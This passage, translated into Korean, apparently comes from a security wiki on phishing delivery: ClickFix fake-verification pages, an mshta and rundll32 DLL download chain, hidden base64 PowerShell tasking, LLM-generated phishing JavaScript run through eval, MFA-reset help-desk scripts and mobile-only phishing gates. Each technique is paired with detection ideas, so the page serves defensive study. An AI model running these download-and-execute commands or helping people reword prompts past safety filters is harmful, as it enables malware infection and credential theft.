- Chrome은 유효한 **사용자 동작**과 리디렉션을 연결하고 팝업 차단 우회를 개선하기 위해 `click` 대신 `mousedown`을 사용하는 경우가 많습니다.
- 일부 변종은 `about:blank`를 미리 열거나 `<a target="_blank">` 클릭을 합성한 뒤에야 TDS URL을 할당합니다.
- 브라우저 측 제한은 흔히 `localStorage`에 저장되므로, **첫 클릭**은 멀웨어로 연결될 수 있지만 새로고침이나 재시도는 정상처럼 보이는 표시 링크로 연결될 수 있습니다.
- TDS는 리퍼러, 진입 도메인, GEO, 브라우저/기기 지문, VPN/데이터센터 검사, 클릭 컨텍스트, 세션별 카운터를 기준으로 접근을 제어할 수 있어 분석가의 재현 결과가 일정하지 않을 수 있습니다.

방어 아이디어:
- **표시된** `href`와 클릭 시점에 생성되는 **실제** 탐색 대상을 비교합니다.
- `window.open`, `about:blank` 또는 합성 앵커 클릭과 관련해 `preventDefault()`와 `stopImmediatePropagation()`을 모두 호출하는 `document.addEventListener(..., true)` 핸들러를 찾아보세요.
- 모두 동일한 CloudFront/JS 단계를 로드하는 신규 등록 소프트웨어 다운로드 도메인 무리는 SEO 포이즈닝/TDS 패턴을 나타내는 강력한 신호로 취급합니다.

### <span class="translation-source-anchor" id="clickfix-from-fake-verification-pages--archive-looking-lolbas-fetches"></span>가짜 인증 페이지를 이용한 ClickFix + 아카이브로 위장한 LOLBAS 페치
일부 TDS 분기는 가짜 인증 페이지(Cloudflare/IUAM 스타일)로 이어져 피해자에게 다음과 같은 신뢰할 수 있는 Windows 바이너리를 실행하라고 안내합니다.<sup>[[9]](#references)</sup>

```cmd
C:\Windows\SysWOW64\mshta.exe https://example[.]com/navy.7z
```

Notes:
- `mshta.exe`는 URL이 `.7z` 아카이브인 것처럼 위장하더라도 응답 시작 부분의 **HTA/VBScript를 실행**합니다. 뒤에 붙은 아카이브 데이터는 완전히 미끼일 수 있습니다.
- 후속 단계에서는 파일 형식을 계속 속이는 경우가 많습니다(`.rtf`는 PowerShell용, `.asar`는 Python용, 패딩된 바이너리가 들어 있는 ZIP 등). 그런 다음 **수동 PE 매핑/메모리 내 실행**으로 전환합니다.
- 이러한 공격 체인에 대응 중이라면 **첫 실행 성공 시점의 네트워크 및 메모리**를 보존하세요. 이후 재현에서는 정상적인 설치 프로그램/SFX 경로만 나타나거나, 페이로드/키 공개가 원래 TDS 세션에 묶여 있어 실패할 수 있습니다.

### <span class="translation-source-anchor" id="clickfix-dll-delivery-tradecraft-fake-cert-update"></span>ClickFix DLL 전달 기법(가짜 CERT 업데이트)
* 미끼: **업데이트** 버튼을 누르면 단계별 “수정” 지침이 표시되는 국가 CERT 권고문 복제본입니다. 피해자는 DLL을 다운로드하고 `rundll32`를 통해 실행하는 배치 파일을 실행하라는 안내를 받습니다.<sup>[[12]](#references)</sup>
* 관찰된 일반적인 배치 파일 체인:
  ```cmd
  echo powershell -Command "Invoke-WebRequest -Uri 'https://example[.]org/notepad2.dll' -OutFile '%TEMP%\notepad2.dll'"
  echo timeout /t 10
  echo rundll32.exe "%TEMP%\notepad2.dll",notepad
  ```
  * `Invoke-WebRequest`가 페이로드를 `%TEMP%`에 저장하고, 짧은 대기 시간으로 네트워크 지연을 감춘 다음, `rundll32`가 내보낸 진입점(`notepad`)을 호출합니다.
* DLL은 호스트 식별 정보를 비컨으로 전송하고 몇 분마다 C2를 폴링합니다. 원격 명령은 **base64로 인코딩된 PowerShell**로 전달되어 정책 우회와 함께 숨김 모드로 실행됩니다.
  ```powershell
  powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command "[System.Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('<b64_task>')) | Invoke-Expression"
  ```
  * 이를 통해 C2의 유연성이 유지됩니다(서버에서 DLL을 업데이트하지 않고도 작업을 바꿀 수 있음). 또한 콘솔 창을 숨깁니다. `rundll32.exe`의 자식 프로세스인 PowerShell이 `-WindowStyle Hidden`, `FromBase64String`, `Invoke-Expression`을 함께 사용하는지 찾아보세요.
* 방어자는 `...page.php?tynor=<COMPUTER>sss<USER>` 형식의 HTTP(S) 콜백과 DLL 로드 이후 5분 간격의 폴링을 찾아볼 수 있습니다.

---

## <span class="translation-source-anchor" id="display-triggered-malvertising-through-rtb"></span>RTB를 통한 디스플레이 기반 악성 광고

클릭이 필요한 스폰서 검색 결과와 달리, RTB 광고는 크리에이티브가 웹사이트나 앱에서 렌더링될 때 서드파티 JavaScript를 로드할 수 있습니다. Citizen Lab은 광고 태그가 광고 식별자를 사용해 별도의 의사결정 서버를 호출하는 사례를 관찰했습니다. 대부분의 노출에서는 빈 응답이 반환되었고, 일부 노출에는 JavaScript가 전달될 수 있었습니다. 따라서 재생 중에 무해한 응답이 나타났다고 해서 모든 시청자가 동일한 콘텐츠를 받았다고 단정할 수는 없습니다.<sup>[[14]](#references)</sup>

이는 **전달 메커니즘**일 뿐, 그 자체로 익스플로잇은 아닙니다. 광고 렌더링 컨텍스트에서 JavaScript를 실행한다고 해서 스파이웨어가 자동으로 설치되는 것은 아닙니다. 기반이 된 브라우저 또는 OS 익스플로잇은 공개되지 않았으므로, 광고 노출이나 의사결정 서버 요청만으로는 감염을 입증할 수 없습니다. RTB 타기팅의 식별자 연결 측면은 [위협 모델링 및 신원 분리](../../privacy/threat-modeling-and-identity-separation.md)를 참조하세요.<sup>[[14]](#references)</sup>

## <span class="translation-source-anchor" id="ai-enhanced-phishing-operations"></span>AI 기반 피싱 작전
공격자는 이제 **LLM 및 음성 복제 API**를 연계해 완전히 개인화된 미끼를 만들고 실시간으로 상호작용합니다.

| 계층 | 위협 행위자의 활용 사례 |
|-------|-----------------------------|
|자동화|문구를 무작위로 바꾸고 추적 링크를 포함해 이메일/SMS 10만 건 이상을 생성하고 전송합니다.|
|생성형 AI|공개된 인수·합병 정보나 소셜 미디어의 사적인 농담을 언급하는 *일회성* 이메일을 작성하고, 콜백 사기에는 딥페이크 CEO 음성을 사용합니다.|
|에이전트형 AI|도메인을 자율적으로 등록하고, 공개 출처 정보를 수집하며, 피해자가 링크를 클릭했지만 자격 증명을 제출하지 않은 경우 다음 단계의 이메일을 작성합니다.|

**방어:**  
• 신뢰할 수 없는 자동화 시스템에서 전송된 메시지(ARC/DKIM 이상 징후)를 강조 표시하는 **동적 배너**를 추가합니다.  
• 위험도가 높은 전화 요청에는 **음성 생체인증 챌린지 문구**를 도입합니다.  
• 인식 제고 프로그램에서 AI가 생성한 미끼를 지속적으로 모의합니다. 정적인 템플릿은 더 이상 유효하지 않습니다.

참고 항목 – 자격 증명 피싱을 위한 에이전트형 브라우징 악용:

{{#ref}}
ai-agent-mode-phishing-abusing-hosted-agent-browsers.md
{{#endref}}

참고 항목 – 비밀 정보 목록 작성 및 탐지를 위한 AI 에이전트의 로컬 CLI 도구 및 MCP 악용:

{{#ref}}
ai-agent-abuse-local-ai-cli-tools-and-mcp.md
{{#endref}}

## <span class="translation-source-anchor" id="llm-assisted-runtime-assembly-of-phishing-javascript-in-browser-codegen"></span>LLM을 활용한 피싱 JavaScript의 런타임 조립(브라우저 내 코드 생성)

공격자는 무해해 보이는 HTML을 배포한 뒤, **런타임에 정보 탈취 코드를 생성**하도록 **신뢰할 수 있는 LLM API**에 JavaScript를 요청하고, 이를 브라우저에서 실행할 수 있습니다(예: `eval` 또는 동적 `<script>`).<sup>[[8]](#references)</sup>

1. **난독화 수단으로서의 프롬프트:** 프롬프트에 유출 URL/Base64 문자열을 인코딩하고, 안전 필터를 우회하며 환각을 줄이도록 문구를 반복 수정합니다.
2. **클라이언트 측 API 호출:** 페이지가 로드되면 JS가 공개 LLM(Gemini/DeepSeek 등) 또는 CDN 프록시를 호출합니다. 정적 HTML에는 프롬프트/API 호출만 포함됩니다.
3. **조립 및 실행:** 응답을 이어 붙여 실행합니다(방문할 때마다 다형적으로 변경):

```javascript
fetch("https://llm.example/v1/chat",{method:"POST",body:JSON.stringify({messages:[{role:"user",content:promptText}]}),headers:{"Content-Type":"application/json",Authorization:`Bearer ${apiKey}`}})
  .then(r=>r.json())
  .then(j=>{const payload=j.choices?.[0]?.message?.content; eval(payload);});
```

4. **피싱/유출:** 생성된 코드는 유인 문구를 개인화하고(예: LogoKit 토큰 파싱), 프롬프트에 숨겨진 엔드포인트로 인증 정보를 전송합니다.

**회피 특성**
- 트래픽은 잘 알려진 LLM 도메인이나 평판이 좋은 CDN 프록시를 거치며, 때로는 WebSocket을 통해 백엔드에 연결됩니다.
- 정적 페이로드가 없으며, 악성 JS는 렌더링된 후에만 존재합니다.
- 비결정적 생성으로 세션마다 **고유한** 정보 탈취 코드가 만들어집니다.

**탐지 아이디어**
- JS를 활성화한 샌드박스를 실행하고, LLM 응답에서 비롯된 **런타임 `eval`/동적 스크립트 생성**을 탐지합니다.
- 프런트엔드에서 LLM API로 POST 요청을 보낸 직후 반환된 텍스트에 `eval`/`Function`을 사용하는지 조사합니다.
- 클라이언트 트래픽에서 승인되지 않은 LLM 도메인이 발견되고 이어서 인증 정보 POST 요청이 발생하면 경보를 울립니다.

---

## <span class="translation-source-anchor" id="mfa-fatigue--push-bombing-variant--forced-reset"></span>MFA 피로 공격/푸시 폭탄 변종 – 강제 재설정
기존의 푸시 폭탄 공격 외에도 공격자는 헬프데스크 통화 중 간단히 **새 MFA 등록을 강제해** 사용자의 기존 토큰을 무효화합니다. 이후 나타나는 로그인 프롬프트는 피해자에게 정상적인 것으로 보입니다.

```text
[Attacker]  →  Help-Desk:  “I lost my phone while travelling, can you unenrol it so I can add a new authenticator?”
[Help-Desk] →  AzureAD: ‘Delete existing methods’ → sends registration e-mail
[Attacker]  →  Completes new TOTP enrolment on their own device
```

AzureAD/AWS/Okta 이벤트에서 **`deleteMFA` + `addMFA`** 가 **같은 IP에서 몇 분 이내에** 발생하는지 모니터링합니다.



## <span class="translation-source-anchor" id="clipboard-hijacking--pastejacking"></span>클립보드 탈취/붙여넣기 공격

공격자는 침해되었거나 타이포스쿼팅된 웹페이지를 통해 피해자의 클립보드에 악성 명령을 몰래 복사한 다음, 사용자가 이를 **Win + R**, **Win + X** 또는 터미널 창에 붙여넣도록 유도해 다운로드나 첨부 파일 없이 임의의 코드를 실행할 수 있습니다.


{{#ref}}
clipboard-hijacking.md
{{#endref}}

## <span class="translation-source-anchor" id="mobile-phishing--malicious-app-distribution-android--ios"></span>모바일 피싱 및 악성 앱 배포(Android 및 iOS)


{{#ref}}
mobile-phishing-malicious-apps.md
{{#endref}}

### <span class="translation-source-anchor" id="whatsapp-device-linking-hijack-via-qr-social-engineering"></span>QR 코드 사회공학을 통한 WhatsApp 기기 연결 탈취
* 유인 페이지(예: 가짜 정부 부처/CERT “채널”)에 WhatsApp Web/Desktop QR 코드가 표시되고 피해자에게 이를 스캔하라고 안내해, 공격자를 **연결된 기기**로 몰래 추가합니다.<sup>[[12]](#references)</sup>
* 공격자는 세션이 제거될 때까지 채팅과 연락처를 즉시 확인할 수 있습니다. 피해자는 나중에 “새 기기 연결됨” 알림을 볼 수 있으며, 방어 담당자는 신뢰할 수 없는 QR 페이지 방문 직후 발생한 예상치 못한 기기 연결 이벤트를 조사할 수 있습니다.

### <span class="translation-source-anchor" id="mobilegated-phishing-to-evade-crawlerssandboxes"></span>크롤러/샌드박스 회피를 위한 모바일 전용 피싱
공격자는 데스크톱 크롤러가 최종 페이지에 도달하지 못하도록 간단한 기기 검사 뒤에 피싱 흐름을 숨기는 경우가 점점 늘고 있습니다. 일반적인 패턴은 터치 지원 DOM인지 확인하고 그 결과를 서버 엔드포인트로 전송하는 작은 스크립트입니다. 모바일이 아닌 클라이언트에는 HTTP 500 오류(또는 빈 페이지)를 반환하고, 모바일 사용자에게는 전체 흐름을 제공합니다.<sup>[[7]](#references)</sup>

간단한 클라이언트 측 코드 조각(일반적인 로직):

```html
<script src="/static/detect_device.js"></script>
```

`detect_device.js` 로직(간소화):

```javascript
const isMobile = ('ontouchstart' in document.documentElement);
fetch('/detect', {method:'POST', headers:{'Content-Type':'application/json'}, body: JSON.stringify({is_mobile:isMobile})})
  .then(()=>location.reload());
```

흔히 관찰되는 서버 동작:
- 첫 로드 시 세션 쿠키를 설정합니다.
- `POST /detect {"is_mobile":true|false}` 요청을 받습니다.
- `is_mobile=false`인 경우 이후 GET 요청에 500 오류(또는 자리 표시자)를 반환하고, `true`인 경우에만 피싱 콘텐츠를 제공합니다.

위협 추적 및 탐지 휴리스틱:
- urlscan 쿼리: `filename:"detect_device.js" AND page.status:500`
- 웹 텔레메트리: `GET /static/detect_device.js` → `POST /detect` → 모바일이 아닌 경우 HTTP 500으로 이어지는 시퀀스. 정상적인 모바일 피해자 경로에서는 후속 HTML/JS와 함께 200을 반환합니다.
- 콘텐츠가 `ontouchstart` 또는 유사한 기기 확인에만 따라 달라지는 페이지는 차단하거나 면밀히 조사하세요.

방어 팁:
- 모바일과 유사한 지문을 사용하고 JS를 활성화한 상태로 크롤러를 실행해 제한된 콘텐츠를 드러내세요.
- 새로 등록된 도메인에서 `POST /detect` 이후 의심스러운 500 응답이 발생하면 경고를 생성하세요.

## <span class="translation-source-anchor" id="server-gated-camera-checks-in-fake-interviews"></span>가짜 면접에서 서버가 제어하는 카메라 확인

가짜 면접 포털은 카메라 오류를 내세워 가짜 드라이버를 설치하도록 유도할 수 있습니다. 한 포털에서는 시작 버튼이 `driverStatus` 계정에 대해 서버가 제공한 상태를 확인한 **후** `navigator.mediaDevices.getUserMedia()`를 호출했습니다. 상태가 0이면 카메라 요청을 건너뛰고 6초 동안 확인 중 상태를 표시한 다음 호환성 오류를 보여 주었습니다. 실제 카메라 요청은 드라이버를 설치한 것으로 표시된 계정에만 실행되었습니다. 비디오는 선택 사항이었으므로 오류는 기술적 필수 조건이 아니라 미끼였습니다.<sup>[[15]](#references)</sup>

오류 메시지는 지원자에게 “권장 VS Code 구성” 페이지로 이동하도록 안내했습니다. 해당 페이지는 브라우저 사용자 에이전트를 사용해 플랫폼별 다운로드를 선택하고 지원자에게 이를 로컬에서 실행하라고 안내했습니다. 다운로드한 설치 프로그램은 Node 로더를 가져와 실행했습니다. 카메라 페이지만 열어서는 코드가 실행되지 않았습니다. 같은 채용 절차에서는 별도의 [빌드 시점 Tailwind 플러그인 트리거](../../pentesting-web/dependency-confusion.md#related-pattern-build-time-execution-through-a-project-plugin)를 사용하는 과제 프로젝트도 제공했습니다.<sup>[[15]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [피싱에 사용되는 도메인 변형 생성하기 (Zeltser)](https://zeltser.com/domain-name-variations-in-phishing/)
- [2] [피싱 찾기: 도구와 기법 (0xPatrik)](https://0xpatrik.com/phishing-domains/)
- [3] [noVNC를 사용해 자격 증명을 탈취하고 2FA 우회하기 (mr.d0x)](https://mrd0x.com/bypass-2fa-using-novnc/)
- [4] [EvilnoVNC로 세션 탈취 및 2FA 우회하기 (darkbyte.net)](https://darkbyte.net/robando-sesiones-y-bypasseando-2fa-con-evilnovnc/)
- [5] [Debian Wheezy에서 Postfix로 DKIM 설치 및 구성하는 방법 (DigitalOcean)](https://www.digitalocean.com/community/tutorials/how-to-install-and-configure-dkim-with-postfix-on-debian-wheezy)
- [6] [2025 Unit 42 글로벌 사고 대응 보고서 – 사회공학 에디션](https://unit42.paloaltonetworks.com/2025-unit-42-global-incident-response-report-social-engineering-edition/)
- [7] [사일런트 스미싱 – 모바일 대상 피싱 인프라와 휴리스틱 (Sekoia.io)](https://blog.sekoia.io/silent-smishing-the-hidden-abuse-of-cellular-router-apis/)
- [8] [런타임 어셈블리 공격의 새로운 지평: LLM을 활용한 실시간 피싱 JavaScript 생성](https://unit42.paloaltonetworks.com/real-time-malicious-javascript-through-llms/)
- [9] [사칭, 클릭 하이재킹, TDS: 멀웨어 배포 생태계 내부](https://research.checkpoint.com/2026/impersonation-click-hijacking-and-tds-inside-a-malware-distribution-ecosystem/)
- [10] [Windows.com 비트스쿼팅 (Remy Hax)](https://remyhax.xyz/posts/bitsquatting-windows/)
- [11] [비트 플리핑으로 Microsoft의 windows.com 트래픽 하이재킹하기 (BleepingComputer)](https://www.bleepingcomputer.com/news/security/hijacking-traffic-to-microsoft-s-windowscom-with-bitflipping/)
- [12] [사랑? 사실은: 파키스탄 표적 스파이웨어 캠페인의 미끼로 사용된 가짜 데이팅 앱](https://www.welivesecurity.com/en/eset-research/love-actually-fake-dating-app-used-lure-targeted-spyware-campaign-pakistan/)
- [13] [ESET GhostChat IoC 및 샘플](https://github.com/eset/malware-ioc/tree/master/ghostchat)
- [14] [AdFection의 실체: Discover-Tech가 표적 광고를 제로 클릭 용병 스파이웨어의 유통 경로로 바꾼 방법](https://citizenlab.ca/research/how-discover-tech-turned-targeted-ads-into-a-pipeline-for-spyware/)
- [15] [JFrog 보안 연구 - Contagious Interview - 감염까지 한 번의 면접](https://research.jfrog.com/post/accurasofthire-fake-interview)
- [16] [체크포인트 리서치 - 반짝인다고 모두 금은 아니다](https://research.checkpoint.com/2026/not-all-that-glitters-is-gold-tracking-copperdragons-sparrow-framework-around-the-globe/)
